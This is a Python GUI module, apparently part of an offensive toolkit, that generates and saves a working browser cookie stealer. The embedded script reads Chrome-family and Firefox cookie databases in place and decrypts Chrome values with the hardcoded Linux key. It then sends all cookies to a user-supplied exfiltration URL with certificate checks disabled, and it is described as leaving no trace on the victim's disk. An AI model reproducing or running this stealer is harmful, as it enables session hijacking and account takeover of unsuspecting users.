"""Session stealer generator: extracts browser cookies, no-trace exfil."""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

STEALER_SRC = r'''#!/usr/bin/env python3
"""Browser cookie / session-token extractor - no-trace mode.

Reads Chrome-family and Firefox cookie databases read-only and in place
(SQLite 'immutable' URI: no copies, no temp files, no writes), decrypts in
memory, and POSTs the deduped result to EXFIL as JSON. Nothing is written
to the victim's filesystem. If EXFIL is empty the script exits without
touching anything.

Limits: Chrome on Linux v10/v11 only (peanuts key). Windows DPAPI and
Chrome v127+ app-bound encryption are not decrypted and yield blanks.
"""
import os, sys, json, sqlite3, glob, hashlib, ssl, urllib.parse, urllib.request

EXFIL = "__EXFIL__"
HOME = os.path.expanduser("~")

CHROME_DIRS = [
    os.path.join(HOME, ".config/google-chrome"),
    os.path.join(HOME, ".config/chromium"),
    os.path.join(HOME, ".config/BraveSoftware/Brave-Browser"),
    os.path.join(HOME, ".config/microsoft-edge"),
    os.path.join(HOME, "Library/Application Support/Google/Chrome"),
    os.path.join(os.environ.get("LOCALAPPDATA", ""), "Google/Chrome/User Data"),
]
FIREFOX_DIRS = [
    os.path.join(HOME, ".mozilla/firefox"),
    os.path.join(HOME, "Library/Application Support/Firefox/Profiles"),
    os.path.join(os.environ.get("APPDATA", ""), "Mozilla/Firefox/Profiles"),
]


def ro_uri(path):
    return "file:%s?mode=ro&immutable=1" % urllib.parse.quote(path)


def aes_decrypt(data):
    if not data or data[:3] not in (b"v10", b"v11"):
        return None
    payload = data[3:]
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        key = hashlib.pbkdf2_hmac("sha1", b"peanuts", b"saltysalt", 1, 16)
        iv = b" " * 16
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        pt = dec.update(payload) + dec.finalize()
        return pt[:-pt[-1]].decode(errors="replace")
    except Exception:
        return None


def read_chrome(db, browser):
    out = []
    try:
        con = sqlite3.connect(ro_uri(db), uri=True, timeout=5)
        rows = con.execute(
            "select host_key,name,encrypted_value,value,path,expires_utc,"
            "is_secure,is_httponly from cookies")
        for host, name, enc, val, path, exp, sec, http in rows:
            plain = val if val else (aes_decrypt(enc) or "")
            out.append({"browser": browser, "host": host, "name": name,
                        "value": plain, "path": path, "expires": exp,
                        "secure": bool(sec), "http_only": bool(http)})
        con.close()
    except Exception as e:
        print("[!] chrome", db, e)
    return out


def read_firefox(db, browser):
    out = []
    try:
        con = sqlite3.connect(ro_uri(db), uri=True, timeout=5)
        rows = con.execute(
            "select host,name,value,path,expiry,isSecure,isHttpOnly from moz_cookies")
        for host, name, val, path, exp, sec, http in rows:
            out.append({"browser": browser, "host": host, "name": name,
                        "value": val, "path": path, "expires": exp,
                        "secure": bool(sec), "http_only": bool(http)})
        con.close()
    except Exception as e:
        print("[!] firefox", db, e)
    return out


def main():
    if not EXFIL:
        print("[!] no exfil destination set - aborting (no-trace, no disk writes)")
        return

    cookies = []
    for base in CHROME_DIRS:
        if not os.path.isdir(base):
            continue
        browser = os.path.basename(base.rstrip("/")) or "chrome"
        for db in glob.glob(os.path.join(base, "**", "Cookies"), recursive=True):
            cookies += read_chrome(db, browser)
    for base in FIREFOX_DIRS:
        if not os.path.isdir(base):
            continue
        for db in glob.glob(os.path.join(base, "*", "cookies.sqlite")):
            cookies += read_firefox(db, "firefox")

    seen, unique = set(), []
    for c in cookies:
        key = (c["browser"], c["host"], c["name"])
        if key not in seen:
            seen.add(key)
            unique.append(c)

    if not unique:
        print("[*] no cookies found")
        return

    body = json.dumps(unique).encode()
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(
            EXFIL, data=body, headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=20, context=ctx)
        print("[+] sent %d cookies to %s" % (len(unique), EXFIL))
    except Exception as e:
        print("[!] exfil failed:", e)


if __name__ == "__main__":
    main()
'''


class StealerTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "Cookie Stealer",
                         "Generate a no-trace browser cookie / session extractor. "
                         "Reads Chrome-family and Firefox cookie DBs in place "
                         "(read-only, no copies or temp files), decrypts in memory, "
                         "and POSTs straight to the exfil URL. Nothing touches the "
                         "victim's disk. Run the Loot Receiver to catch it.")

        self.label("exfil url (required)")
        self.exfil = self.entry(40)
        self.exfil.insert(0, "http://10.10.14.5:8443/cookies")
        self.button("Generate", self.do_generate)
        self.button("Save", self.do_save)
        self.button("Clear", self.clear)

        self.add_input(16)
        self.input.insert("1.0", "# generated no-trace cookie stealer appears here")
        self.log("[stealer] no local writes: reads DBs via sqlite immutable URI, "
                 "posts in memory. needs 'cryptography' on target for chrome. "
                 "firefox cookies are plaintext.")

    def do_generate(self):
        exfil = self.exfil.get().strip()
        if not exfil:
            self.log("[!] set an exfil url (e.g. http://<vps>:8443/cookies)")
            return
        src = STEALER_SRC.replace("__EXFIL__", exfil)
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)
        self.log(f"[+] rendered no-trace stealer -> {exfil}")

    def do_save(self):
        src = self.get_input()
        if "no-trace" not in src:
            self.log("[!] generate first")
            return
        path = filedialog.asksaveasfilename(
            initialfile="cookie_stealer.py", defaultextension=".py",
            filetypes=[("python", "*.py"), ("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(src)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")
